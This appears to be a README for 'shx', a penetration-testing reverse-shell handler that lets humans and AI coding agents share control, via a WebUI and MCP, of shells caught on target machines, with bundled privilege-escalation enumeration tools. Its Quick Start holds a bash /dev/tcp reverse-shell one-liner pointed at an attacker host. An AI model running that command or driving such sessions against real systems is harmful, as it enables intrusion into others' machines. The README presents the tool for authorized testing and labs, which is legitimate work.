# shx — Shared Shell Exchange

[![M8ven Score](https://m8ven.ai/badge/mcp/ghxstsec-shx-gpkx44?v=31b7c263853e0a9967af3aff5214bb97)](https://m8ven.ai/mcp/ghxstsec-shx-gpkx44?s=readme)


> **Penelope + tmux + MCP** over the same live reverse shell — a multi-session shell handler with a local WebUI where humans and coding agents share control in real time.

---

## Why shx?

When an agent runs `nc -lvnp` on its own, it blocks, chokes on interactive prompts (`[sudo] password`), or floods its context window with megabytes of `linpeas` output. Meanwhile, you cannot see or steer what is happening on the target.

**shx** puts a single daemon in charge of every socket and turns both you and your agent into subscribers on the same event bus:

- **One live session, shared in real time** — type in the browser (`xterm.js`) while your agent runs structured commands via MCP, HTTP, or CLI.
- **Explicit turn-taking (leases)** — only one driver writes at a time; the human can always **Take over** immediately.
- **Structured `exec` state machine** — commands return `done`, `awaiting_input`, `awaiting_approval`, `tui`, `busy`, or `dead` instead of hanging or dumping raw terminal noise.
- **Clean terminal** — internal probes, file deliveries, artifact queries, and `__SHX_*__` markers are marked `internal` and stripped from the WebUI terminal.
- **Multi-shell PrivEsc Arsenal** — 15 bundled Linux, Docker, and Windows enumeration tools, isolated per session (`/tmp/.shx-<sid>-<tool>`), with live background polling and structured findings + step-by-step guides.
- **Token-efficient & local-model friendly** — bounded output budgets, server-side `grep`/`summary`/`findings` parsing, and a `--profile small` MCP mode (1 KB budget, 5 s timeouts).
- **Local-first & offline-ready** — binds to `127.0.0.1` by default, vendors `xterm.js` locally, and sends zero telemetry.

---

## Architecture

```text
target ──TCP──▶ shx daemon ──┬── WebSocket ──▶ WebUI (xterm.js + 4-tab dock)
                             ├── MCP stdio   ──▶ Agent (OpenCode, Claude Code, Cursor…)
                             └── HTTP / CLI  ──▶ shx <command> / scripts

                daemon = socket owner + event bus + pyte screen + lease manager + SQLite store
```

For the full design specification, see [`docs/ARCHITECTURE.md`](docs/ARCHITECTURE.md).

---

## Installation

Requires Python 3.11+ and [`uv`](https://docs.astral.sh/uv/).

```bash
git clone https://github.com/Ghxstsec/shx.git
cd shx
uv venv --python 3.13
uv pip install -e ".[dev]"
```

The WebUI uses vendored `xterm.js` assets (already included). If you ever need to refresh them:

```bash
./scripts/fetch_web_deps.sh
```

---

## Quick Start

```bash
# 1. Start the daemon and local WebUI (prints the auth token & URL)
uv run shx serve

# 2. Open a TCP listener
uv run shx listen 4444 --name victim

# 3. Catch a shell from the target
#    bash -i >& /dev/tcp/<LHOST>/4444 0>&1

# 4. Open the WebUI in your browser (auto-authenticates with the local token)
uv run shx ui
```

You can also drive any session from the CLI:

```bash
uv run shx ls
uv run shx probe <sid>
uv run shx upgrade <sid>
uv run shx exec <sid> "id"
uv run shx screen <sid>
```

---

## Interactive WebUI

Open `http://127.0.0.1:7777` (or run `shx ui`):

- **Session Sidebar**: live/dead status, OS avatar, dialect/TTY/driver badges, instant search filter, and bus memory stats. Automatically reconnects to your last active session on reload.
- **Terminal Pane**: `xterm.js` with auto-fit, cursor/I/O counters, `follow` toggle, `Secret` input arming, `Probe`, `TTY` upgrade, and `Take over` lease stealing.
- **Command Palette (`Ctrl/Cmd + K`)**: quick-launch listeners, probe/upgrade actions, synced tools, and artifact analysis.
- **Resizable 4-Tab Dock (`Alt + 1..4`)**:
  1. **Tools (PrivEsc Arsenal)**: filter by category (`all`, `enum`, `docker`, `windows`), sync tools individually or all at once, pass extra args, and watch background jobs poll live (`running · N lines` → `done · N lines`).
  2. **Findings**: parses enumeration artifacts into high-signal cards (`Credentials`, `Sudo rules`, `Capabilities`, `SUID binaries`, `Cron`, `Interactive users`) plus **actionable step-by-step guides** explaining each finding, verification commands, and remediation.
  3. **Audit**: real-time filterable log of every input written by `human`, `agent`, or `shx`.
  4. **Target**: OS, arch, shell, user, host, CWD, TTY state, and available target binaries from the last probe.

---

## Multi-Shell PrivEsc Arsenal

`shx` bundles a manifest-driven catalog ([`src/shx/arsenal/manifest.yaml`](src/shx/arsenal/manifest.yaml)) of 15 enumeration tools across Linux, Docker, and Windows (`linpeas`, `lse`, `linenum`, `les`, `linuxprivchecker`, `upc`, `suid3num`, `pspy64`, `pspy32`, `deepce`, `winpeas`, `powerup`, `seatbelt`, `sharpup`, `sherlock`).

- **Session-isolated paths**: binaries and outputs are scoped per session (`/tmp/.shx-<sid>-<tool>` and `/tmp/.shx-<sid>-<tool>.out`, or `%TEMP%\shx-<sid>-...` on Windows) so multiple concurrent shells never overwrite each other.
- **Minimal-target friendly**: delivery automatically picks `curl`, `wget`, `python3`, `python`, `certutil`, or pure `base64` chunked upload; background execution uses pure POSIX `sh` (`</dev/null >/dev/null 2>&1 &`) without requiring `nohup`, `docker`, or elevated privileges.
- **Completion tracking**: background runs write a `.done` exit marker and report line/byte progress via `/api/sessions/{sid}/artifact-status`.

```bash
shx arsenal list
shx arsenal sync linpeas deepce    # downloads & pins SHA-256 in ~/.shx/arsenal/pins.json
shx arsenal run <sid> linpeas      # delivers, runs in background, registers artifact
shx findings <sid> /tmp/.shx-<sid>-linpeas.out
shx grep <sid> /tmp/.shx-<sid>-linpeas.out "SUID|NOPASSWD"
shx summary <sid> /tmp/.shx-<sid>-linpeas.out
```

---

## Connecting an Agent (MCP)

`shx mcp` exposes a thin stdio MCP proxy over the running daemon, so multiple agents and the WebUI share the exact same live sessions.

### OpenCode (`opencode.json`)

```jsonc
{
  "mcp": {
    "shx": {
      "type": "local",
      "command": ["uv", "run", "--directory", "/path/to/shx", "shx", "mcp"],
      "enabled": true
    }
  }
}
```

### Claude Code / Cursor

```json
{
  "mcpServers": {
    "shx": {
      "command": "/path/to/shx/.venv/bin/shx",
      "args": ["mcp"]
    }
  }
}
```

### Local Models (`--profile small`)

For smaller local models with tighter context windows, start the MCP server with the compact profile (1 KB output budget, 5 s timeouts):

```bash
shx mcp --profile small
```

### Exposed MCP Tools

`shx_list`, `shx_exec`, `shx_read`, `shx_write`, `shx_screen`, `shx_lease`, `shx_probe`, `shx_tty_upgrade`, `shx_upload`, `shx_arsenal_list`, `shx_arsenal_run`, `shx_grep`, `shx_summary`, `shx_findings`, `shx_budget`, `shx_mark`.

---

## Human ↔ Agent Handoff & Approval Gate

1. **Interactive prompts**: if the agent runs `sudo -l`, `shx_exec` returns `state="awaiting_input"` with `prompt_hint="[sudo] password for user:"` instead of hanging. You type the password in the WebUI, and the agent continues.
2. **Secret input hygiene**: when a password prompt is detected (or armed manually via the **Secret** button / `--secret` / `secret=true`), keystrokes reach the target socket untouched while bus events, audit logs, and asciicast recordings store `[redacted]`.
3. **Destructive-command approval**: gated commands return `state="awaiting_approval"`. The WebUI pops a confirmation modal with the exact command and reason; if approved, it executes as `human:web` and is recorded in the audit log.
4. **Lease preemption**: if the human is typing, the agent receives `state="busy"`. The human can always click **Take over** in the WebUI.

---

## CLI Reference

| Command | Description |
| --- | --- |
| `shx serve [--host --port --profile]` | Start the daemon, REST/WS API, and WebUI |
| `shx listen PORT [--host --name]` | Open a TCP reverse-shell listener |
| `shx ls` / `shx sessions` | List active and closed sessions |
| `shx exec SID "cmd"` | Execute command with bounded output and state |
| `shx read SID [--cursor N --mode tail\|head\|middle\|grep\|summary]` | Read output delta |
| `shx write SID "text" [--secret]` | Write raw input (with optional secret redaction) |
| `shx screen SID [--lines 40]` | Render current `pyte` terminal viewport (for TUIs) |
| `shx probe SID` | Detect OS, arch, shell, user, TTY, and binaries |
| `shx upgrade SID [--cols --rows]` | Upgrade shell to an interactive PTY |
| `shx upload SID FILE [--remote PATH]` | Upload a local file to the target |
| `shx arsenal list\|sync\|run` | Manage and run bundled PrivEsc tools |
| `shx findings SID ARTIFACT` | Extract structured findings & guides from an artifact |
| `shx grep SID ARTIFACT PATTERN` | Search a remote artifact without dumping it |
| `shx summary SID ARTIFACT` | Summarize a remote artifact |
| `shx artifacts SID` | List artifacts recorded for a session |
| `shx mark SID LABEL` | Insert a timeline marker in the session log |
| `shx export SID [--redact]` | Export session asciicast + audit bundle as a `.zip` |
| `shx stats` | Show session counts and bus memory usage |
| `shx kill SID` | Close a session |
| `shx mcp [--profile default\|small]` | Run the stdio MCP server |
| `shx ui` / `shx token` | Open the WebUI / print the daemon auth token |

---

## Environment Variables & Memory Limits

| Variable | Description |
| --- | --- |
| `SHX_HOME` | Data directory (default `~/.shx`) |
| `SHX_LHOST` | Attacker IP/interface advertised to targets for HTTP tool delivery |

The daemon bounds in-memory retention per session (`max_events = 20000`, `max_bytes = 8 MiB`, `MAX_CAPTURE = 4 MiB` per `exec`, and `dead_session_ttl = 3600 s`).

---

## Security & Authorized Use

- Binds to `127.0.0.1` by default; binding elsewhere logs an explicit warning.
- Uses a 32-byte bearer token stored with `0600` permissions in `~/.shx/config.json` and `~/.shx/daemon.json`.
- Target output is tagged as untrusted data (`untrusted-target-output`) to help mitigate prompt injection.
- **Intended exclusively for CTFs, home labs, and authorized security assessments.** Do not expose the control API to untrusted networks.

---

## Development & Tests

```bash
uv run pytest -q
uv run ruff check src tests
```

